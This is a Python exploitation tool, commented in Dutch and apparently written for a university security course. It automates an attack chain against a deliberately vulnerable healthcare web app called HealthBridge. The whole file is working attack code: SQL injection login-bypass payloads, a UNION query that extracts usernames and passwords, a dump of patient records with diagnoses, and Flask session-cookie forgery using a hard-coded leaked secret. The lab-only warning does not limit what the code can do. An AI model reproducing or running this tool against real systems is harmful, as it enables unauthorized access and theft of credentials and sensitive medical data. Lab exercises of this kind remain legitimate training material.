#!/usr/bin/env python3
"""
phantom_med.py — Geautomatiseerde exploitatietool voor het HealthBridge-lab
===========================================================================

Automatiseert de volledige PHANTOM-MED-aanvalsketen tegen de kwetsbare
HealthBridge-webapplicatie, als onderdeel van de cursus Security Expert
(PXL — Python Hacking Tools). De tool bundelt losse stappen tot één
reproduceerbaar offensief hulpmiddel met CLI, logging en JSON-rapportage.

Aanvalsmodules
--------------
  recon      — bereikbaarheid + technologie-fingerprint van het doelwit
  bypass     — SQL injection login bypass (OWASP A03 / CWE-89 / T1190)
  creds      — UNION-based credential-extractie uit de users-tabel (T1555)
  patients   — dump van alle patiëntrecords via boolean-based SQLi (T1005)
  forge      — Flask session forgery met het gelekte secret (OWASP A02 / CWE-798)
  full       — voert de hele keten uit en schrijft een JSON-rapport

!!  ETHISCH GEBRUIK  !!
Uitsluitend te gebruiken tegen de EIGEN HealthBridge-labomgeving waarvoor
toestemming bestaat. Draai dit nooit tegen systemen die je niet mag testen.

Gebruik
-------
  python phantom_med.py --url http://localhost:8080 full
  python phantom_med.py --url http://localhost:8080 creds --json out.json
  python phantom_med.py --url https://<app>.azurewebsites.net bypass -v
"""
from __future__ import annotations

import argparse
import json
import logging
import re
import sys
from dataclasses import dataclass, field, asdict
from datetime import datetime, timezone
from typing import Any

try:
    import requests
except ImportError:
    sys.exit("[-] Vereist pakket ontbreekt: pip install requests")

# --------------------------------------------------------------------------- #
#  Presentatie
# --------------------------------------------------------------------------- #
class C:
    """ANSI-kleuren (werken in Windows Terminal, PowerShell 7 en Linux)."""
    R = "\033[91m"; G = "\033[92m"; Y = "\033[93m"; B = "\033[94m"
    C = "\033[96m"; W = "\033[97m"; DIM = "\033[2m"; BOLD = "\033[1m"; X = "\033[0m"


BANNER = rf"""{C.C}{C.BOLD}
  ____  _   _    _    _   _ _____ ___  __  __       __  __ _____ ____
 |  _ \| | | |  / \  | \ | |_   _/ _ \|  \/  |     |  \/  | ____|  _ \
 | |_) | |_| | / _ \ |  \| | | || | | | |\/| |_____| |\/| |  _| | | | |
 |  __/|  _  |/ ___ \| |\  | | || |_| | |  | |_____| |  | | |___| |_| |
 |_|   |_| |_/_/   \_\_| \_| |_| \___/|_|  |_|     |_|  |_|_____|____/
{C.X}{C.DIM}  HealthBridge lab exploitation framework — Security Expert (PXL){C.X}
{C.Y}  [!] Alleen voor geautoriseerd labgebruik.{C.X}
"""

log = logging.getLogger("phantom-med")


# --------------------------------------------------------------------------- #
#  Resultaatmodel
# --------------------------------------------------------------------------- #
@dataclass
class Report:
    target: str
    started: str = field(default_factory=lambda: datetime.now(timezone.utc).isoformat())
    reachable: bool = False
    server: str | None = None
    login_bypass: dict[str, Any] = field(default_factory=dict)
    credentials: list[dict[str, str]] = field(default_factory=list)
    patients: list[dict[str, str]] = field(default_factory=list)
    forged_session: dict[str, Any] = field(default_factory=dict)
    ttps: list[str] = field(default_factory=list)

    def to_json(self) -> str:
        return json.dumps(asdict(self), indent=2, ensure_ascii=False)


# --------------------------------------------------------------------------- #
#  Kern
# --------------------------------------------------------------------------- #
class PhantomMed:
    """Exploitatie-engine tegen de HealthBridge-lab-app."""

    LOGIN_PAYLOADS = [
        ("' OR '1'='1' --",       "x"),
        ("admin' --",             "x"),
        ("' OR 1=1 LIMIT 1 --",   "x"),
    ]
    # De zoekfunctie selecteert 5 kolommen -> UNION met 5 kolommen.
    UNION_CREDS   = "' UNION SELECT username,password,3,4,5 FROM users--"
    DUMP_PATIENTS = "' OR '1'='1"

    def __init__(self, base_url: str, timeout: int = 20):
        self.base = base_url.rstrip("/")
        self.timeout = timeout
        self.s = requests.Session()
        self.s.headers.update({"User-Agent": "PhantomMed/1.0 (lab)"})

    # ---- helpers --------------------------------------------------------- #
    def _get(self, path: str, **kw) -> requests.Response:
        return self.s.get(self.base + path, timeout=self.timeout, **kw)

    def _post(self, path: str, **kw) -> requests.Response:
        return self.s.post(self.base + path, timeout=self.timeout, **kw)

    @staticmethod
    def _rows(html: str) -> list[list[str]]:
        """Parse <td>-cellen per tabelrij; strip geneste tags."""
        out: list[list[str]] = []
        for tr in re.findall(r"<tr[^>]*>(.*?)</tr>", html, re.S | re.I):
            cells = re.findall(r"<td[^>]*>(.*?)</td>", tr, re.S | re.I)
            if cells:
                out.append([re.sub(r"<[^>]+>", "", c).strip() for c in cells])
        return out

    # ---- modules --------------------------------------------------------- #
    def recon(self, rpt: Report) -> bool:
        log.info("%s[recon]%s doelwit %s", C.B, C.X, self.base)
        try:
            r = self._get("/")
        except requests.RequestException as e:
            log.error("Doelwit onbereikbaar: %s", e)
            return False
        rpt.reachable = r.status_code == 200
        rpt.server = r.headers.get("Server")
        login_form = 'name="username"' in r.text and 'name="password"' in r.text
        log.info("  HTTP %s · Server: %s · loginformulier: %s",
                 r.status_code, rpt.server or "onbekend",
                 f"{C.G}gevonden{C.X}" if login_form else f"{C.R}niet gevonden{C.X}")
        return rpt.reachable

    def login_bypass(self, rpt: Report) -> bool:
        log.info("%s[bypass]%s SQL injection login bypass (T1190)", C.B, C.X)
        for user, pwd in self.LOGIN_PAYLOADS:
            self.s.cookies.clear()
            r = self._post("/login", data={"username": user, "password": pwd},
                           allow_redirects=True)
            ok = r.url.rstrip("/").endswith("/dashboard") or "Welkom terug," in r.text
            status = f"{C.G}GESLAAGD{C.X}" if ok else f"{C.DIM}mislukt{C.X}"
            log.info("  payload %-28s -> %s", repr(user), status)
            if ok:
                rpt.login_bypass = {"success": True, "payload": user,
                                    "landing": r.url}
                rpt.ttps.append("T1190 Exploit Public-Facing Application")
                log.info("  %s[+] authenticatie omzeild zonder geldig wachtwoord%s", C.G, C.X)
                return True
        rpt.login_bypass = {"success": False}
        return False

    def dump_credentials(self, rpt: Report) -> list[dict[str, str]]:
        log.info("%s[creds]%s UNION-based credential-extractie (T1555)", C.B, C.X)
        r = self._get("/search", params={"name": self.UNION_CREDS})
        creds = []
        for row in self._rows(r.text):
            # kolom 0 = username (via patient_id), kolom 1 = password (via first_name)
            if len(row) >= 2 and row[0] and row[1] and row[1].isprintable():
                creds.append({"username": row[0], "password": row[1]})
        rpt.credentials = creds
        for c in creds:
            log.info("  %s%-14s%s : %s%s%s", C.W, c["username"], C.X, C.R, c["password"], C.X)
        if creds:
            rpt.ttps.append("T1555 Credentials from Password Stores")
        log.info("  %s[+] %d credentials geëxtraheerd%s", C.G, len(creds), C.X)
        return creds

    def dump_patients(self, rpt: Report) -> list[dict[str, str]]:
        log.info("%s[patients]%s patiëntdata-exfiltratie (T1005)", C.B, C.X)
        r = self._get("/search", params={"name": self.DUMP_PATIENTS})
        pts = []
        for row in self._rows(r.text):
            if len(row) >= 5 and row[0].startswith("P-"):
                pts.append({"id": row[0], "first_name": row[1], "last_name": row[2],
                            "dob": row[3], "diagnosis": row[4]})
        rpt.patients = pts
        if pts:
            rpt.ttps.append("T1005 Data from Local System")
        log.info("  %s[+] %d patiëntrecords buitgemaakt%s", C.G, len(pts), C.X)
        for p in pts[:5]:
            log.info("    %s %s %s — %s", p["id"], p["first_name"], p["last_name"], p["diagnosis"])
        if len(pts) > 5:
            log.info("    %s... (+%d meer)%s", C.DIM, len(pts) - 5, C.X)
        return pts

    def forge_session(self, rpt: Report, user: str, secret: str) -> str | None:
        log.info("%s[forge]%s Flask session forgery als '%s' (CWE-798)", C.B, C.X, user)
        try:
            from flask import Flask
            from flask.sessions import SecureCookieSessionInterface
        except ImportError:
            log.error("  Flask vereist voor forgery: pip install flask")
            return None
        app = Flask(__name__)
        app.secret_key = secret
        serializer = SecureCookieSessionInterface().get_signing_serializer(app)
        cookie = serializer.dumps({"user": user})
        log.info("  gelekt secret : %s%s%s", C.Y, secret, C.X)
        log.info("  geforgede cookie: %s%s...%s", C.DIM, cookie[:48], C.X)

        # Verifieer: gebruik de geforgede cookie om /dashboard te openen.
        verify = requests.Session()
        verify.cookies.set("session", cookie)
        try:
            r = verify.get(self.base + "/dashboard", timeout=self.timeout,
                           allow_redirects=False)
            valid = r.status_code == 200 and "Welkom terug," in r.text
        except requests.RequestException:
            valid = False
        rpt.forged_session = {"user": user, "cookie": cookie, "verified": valid}
        if valid:
            rpt.ttps.append("T1078 Valid Accounts (forged session)")
            log.info("  %s[+] geforgede sessie aanvaard — ingelogd als %s zonder wachtwoord%s",
                     C.G, user, C.X)
        else:
            log.info("  %s[-] sessie niet aanvaard (ander secret of login vereist)%s", C.Y, C.X)
        return cookie


# --------------------------------------------------------------------------- #
#  CLI
# --------------------------------------------------------------------------- #
def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        description="PHANTOM-MED — geautomatiseerde exploitatie van het HealthBridge-lab",
        formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--url", required=True, help="basis-URL van het doelwit")
    p.add_argument("-v", "--verbose", action="store_true", help="debug-logging")
    p.add_argument("--json", metavar="BESTAND", help="schrijf JSON-rapport naar bestand")
    p.add_argument("--no-banner", action="store_true")
    p.add_argument("--forge-user", default="admin", help="gebruiker om te forgen (forge/full)")
    p.add_argument("--secret", default="healthbridge2024",
                   help="gelekt Flask secret voor session forgery")
    p.add_argument("module", choices=["recon", "bypass", "creds", "patients", "forge", "full"],
                   help="uit te voeren aanvalsmodule")
    return p


def main(argv: list[str] | None = None) -> int:
    args = build_parser().parse_args(argv)
    logging.basicConfig(level=logging.DEBUG if args.verbose else logging.INFO,
                        format="%(message)s")
    if not args.no_banner:
        print(BANNER)

    pm = PhantomMed(args.url)
    rpt = Report(target=args.url)

    if not pm.recon(rpt):
        log.error("%s[-] Doelwit niet bereikbaar — stop.%s", C.R, C.X)
        return 2

    if args.module == "recon":
        pass
    elif args.module == "bypass":
        pm.login_bypass(rpt)
    elif args.module == "creds":
        pm.login_bypass(rpt); pm.dump_credentials(rpt)
    elif args.module == "patients":
        pm.login_bypass(rpt); pm.dump_patients(rpt)
    elif args.module == "forge":
        pm.forge_session(rpt, args.forge_user, args.secret)
    elif args.module == "full":
        pm.login_bypass(rpt)
        pm.dump_credentials(rpt)
        pm.dump_patients(rpt)
        pm.forge_session(rpt, args.forge_user, args.secret)

    # Samenvatting
    uniq_ttps = sorted(set(rpt.ttps))
    log.info("\n%s[summary]%s %d credentials · %d patiënten · %d MITRE-technieken",
             C.C, C.X, len(rpt.credentials), len(rpt.patients), len(uniq_ttps))
    for t in uniq_ttps:
        log.info("  %s•%s %s", C.C, C.X, t)

    if args.json:
        with open(args.json, "w", encoding="utf-8") as f:
            f.write(rpt.to_json())
        log.info("%s[+] JSON-rapport geschreven naar %s%s", C.G, args.json, C.X)

    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        sys.exit(130)
